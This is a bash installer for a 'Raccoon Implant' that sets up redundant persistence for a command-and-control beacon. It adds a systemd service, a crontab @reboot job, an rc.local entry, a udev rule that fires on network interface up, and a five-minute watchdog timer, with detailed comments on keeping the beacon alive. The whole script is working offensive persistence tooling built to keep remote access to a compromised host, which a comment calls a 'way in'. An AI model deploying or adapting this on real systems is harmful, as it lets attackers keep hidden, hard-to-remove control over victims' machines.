#!/bin/bash
# Raccoon Implant — Beacon persistence installer
# Installs multiple autorun mechanisms for the C2 beacon:
#   1. systemd service (primary, most reliable)
#   2. crontab @reboot (survives systemd being disabled)
#   3. rc.local (legacy fallback)
#   4. udev network trigger (beacons when interface comes up)
set -e

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m'

if [ "$EUID" -ne 0 ]; then
    echo -e "${RED}[!] Must run as root (sudo)${NC}"
    exit 1
fi

INSTALL_DIR="/opt/raccoon"
BEACON_CMD="${INSTALL_DIR}/venv/bin/python -m software.c2.beacon_standalone"
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
PROJECT_DIR="$(cd "${SCRIPT_DIR}/../.." && pwd)"

echo -e "${YELLOW}[*] Installing beacon persistence mechanisms${NC}"

# ── 1. systemd service (primary) ──
echo -e "${GREEN}[+] Layer 1: systemd service${NC}"
cp "${PROJECT_DIR}/services/raccoon-beacon.service" /etc/systemd/system/
systemctl daemon-reload
systemctl enable raccoon-beacon.service 2>/dev/null
echo "    raccoon-beacon.service enabled"

# ── 2. crontab @reboot (backup) ──
echo -e "${GREEN}[+] Layer 2: crontab @reboot${NC}"
CRON_LINE="@reboot sleep 45 && cd ${INSTALL_DIR} && PYTHONPATH=${INSTALL_DIR} ${BEACON_CMD} >> /dev/null 2>&1"
(crontab -l 2>/dev/null | grep -v "beacon_standalone" ; echo "${CRON_LINE}") | crontab -
echo "    @reboot cron job installed"

# ── 3. rc.local (legacy fallback) ──
echo -e "${GREEN}[+] Layer 3: rc.local${NC}"
RC_LOCAL="/etc/rc.local"

if [ ! -f "$RC_LOCAL" ]; then
    cat > "$RC_LOCAL" <<'RCEOF'
#!/bin/bash
exit 0
RCEOF
    chmod +x "$RC_LOCAL"
fi

RC_LINE="(sleep 60 && cd ${INSTALL_DIR} && PYTHONPATH=${INSTALL_DIR} ${BEACON_CMD}) &"
if ! grep -q "beacon_standalone" "$RC_LOCAL" 2>/dev/null; then
    sed -i "/^exit 0/i ${RC_LINE}" "$RC_LOCAL"
fi
echo "    rc.local entry added"

# ── 4. udev network trigger ──
echo -e "${GREEN}[+] Layer 4: udev network trigger${NC}"
UPSTREAM=$(grep -oP 'upstream_iface:\s*"\K[^"]+' "${INSTALL_DIR}/configs/raccoon.yaml" 2>/dev/null || echo "eth0")
cat > /etc/udev/rules.d/99-raccoon-beacon.rules <<EOF
ACTION=="add", SUBSYSTEM=="net", KERNEL=="${UPSTREAM}", RUN+="/bin/bash -c '(sleep 30 && cd ${INSTALL_DIR} && PYTHONPATH=${INSTALL_DIR} ${BEACON_CMD}) &'"
EOF
udevadm control --reload-rules 2>/dev/null || true
echo "    udev rule for ${UPSTREAM} installed"

# ── 5. Systemd timer (watchdog for beacon) ──
echo -e "${GREEN}[+] Layer 5: systemd timer watchdog${NC}"
# **The check is a script, and it asks the guard rather than the
# unit.** Two earlier shapes of this were wrong for the same reason:
# they asked `raccoon-beacon.service` about *itself*.
#
#   * `is-active --quiet || restart` cannot tell a deliberate exit 0
#     from a dead process, and on a shipped install this unit exits 0
#     on purpose on every boot -- the duplicate guard is held by
#     raccoon-implant.service. 288 restarts a day.
#   * `show -p Result` answers `success` for a unit that exited 0 on
#     purpose, for one that has never run, for one that is still in
#     ExecStartPre, **and for one that does not exist** -- all four
#     measured on real systemd 252. So it was permanently true in the
#     deployed configuration and the watchdog never restarted anything.
#
# What layer 5 is for is "no beacon is running anywhere". That is
# exactly what the duplicate guard answers: `beacon_standalone` holds
# `flock(LOCK_EX|LOCK_NB)` on /run/raccoon-beacon.pid for as long as it
# lives, whichever unit started it. Measured: `flock -n` on that path
# exits 1 while a holder is alive and 0 when nobody holds it, and the
# empty file it creates is the same one the guard would.
#
# A file and not a `bash -c` string: the quoting is readable, and a
# test can run it with a stubbed `systemctl` on PATH and see what it
# does -- which is what the string form could never be held to.
cat > /usr/local/sbin/raccoon-beacon-check <<'CHKEOF'
#!/bin/bash
# Restart the beacon only when no beacon is running anywhere.
set -u
UNIT=raccoon-beacon.service
GUARD=/run/raccoon-beacon.pid

# A unit already in motion is left alone. `is-active --quiet` is not
# enough on its own: it exits 3 for `activating`, so a unit inside its
# 30-second ExecStartPre would be restarted and the delay reset.
case "$(systemctl show -p ActiveState --value "$UNIT" 2>/dev/null)" in
    active|activating|reloading|deactivating) exit 0 ;;
esac

# **A guard that is not a file is not a guard.** Measured on
# util-linux 2.38.1: `flock -n` on a path that is a **directory** exits
# **0** -- "free" -- while `beacon_standalone.write_pid` opens the same
# path `O_RDWR|O_CREAT` and fails with `EISDIR`. So the two readers of
# one guard disagreed exactly there: this one said "restart it" and the
# start could never succeed, every 300 s for the life of the
# deployment, which is verbatim the 288-restarts-a-day footprint the
# two previous shapes of this check were written to stop. Nothing a
# watchdog does can fix it, so it says so once per run and stops.
if [ -e "$GUARD" ] && [ ! -f "$GUARD" ]; then
    logger -t raccoon-beacon-check \
        "$GUARD is not a regular file, so no beacon can take the guard and \
restarting cannot help" 2>/dev/null || true
    exit 0
fi

# The guard is the question, and `flock` has **four** answers.
# Measured, same util-linux: 0 when nobody holds it, 1 when somebody
# does, 66 when the lock file's directory does not exist, and 73 when
# it cannot be opened -- a read-only or full `/run`. `127` is bash's
# answer when `flock` is not installed. An earlier form read every
# non-zero exit as "a beacon is alive", so a guard it could not open
# silenced the watchdog for good: measured, 73 and 127 both left the
# unit `inactive` with this script answering 0. An earlier version of
# this comment also named "a path replaced by a directory" as a 73; it
# is a 0, and the test above is what that case needs.
#
# `beacon_standalone.write_pid` separates "held" from "cannot be
# written" on purpose -- "a guard that cannot be written ... means
# 'start one and say so', because a device with no beacon is a device
# with no way in" -- and this follows that ruling rather than
# reversing it.
flock -n "$GUARD" -c true
case $? in
    1)  exit 0 ;;                      # held: a beacon is alive
    0)  ;;                             # free: nothing is running
    *)  logger -t raccoon-beacon-check \
            "the guard $GUARD could not be opened, so whether a beacon is \
running is unknown; starting one" 2>/dev/null || true ;;
esac

exec systemctl restart "$UNIT"
CHKEOF
chmod 0755 /usr/local/sbin/raccoon-beacon-check

cat > /etc/systemd/system/raccoon-beacon-check.service <<'EOF'
[Unit]
Description=Raccoon Beacon health check — restart if dead

[Service]
Type=oneshot
ExecStart=/usr/local/sbin/raccoon-beacon-check
EOF

cat > /etc/systemd/system/raccoon-beacon-check.timer <<'EOF'
[Unit]
Description=Check raccoon-beacon every 5 minutes

[Timer]
OnBootSec=120
OnUnitActiveSec=300

[Install]
WantedBy=timers.target
EOF

systemctl daemon-reload
systemctl enable raccoon-beacon-check.timer 2>/dev/null
echo "    Beacon watchdog timer enabled (every 5 min)"

echo ""
echo -e "${GREEN}============================================${NC}"
echo -e "${GREEN}  Beacon persistence installed${NC}"
echo -e "${GREEN}============================================${NC}"
echo ""
echo -e "${YELLOW}Persistence layers:${NC}"
echo "  1. systemd  — raccoon-beacon.service (auto-restart, 30s delay)"
echo "  2. crontab  — @reboot (45s delay)"
echo "  3. rc.local — legacy boot (60s delay)"
echo "  4. udev     — triggers on ${UPSTREAM} interface up (30s delay)"
echo "  5. timer    — systemd timer restarts beacon every 5 min if dead"
echo ""
echo -e "${YELLOW}Staggered delays prevent all instances from racing.${NC}"
echo -e "${YELLOW}PID lock file (/run/raccoon-beacon.pid) prevents duplicates.${NC}"
echo ""
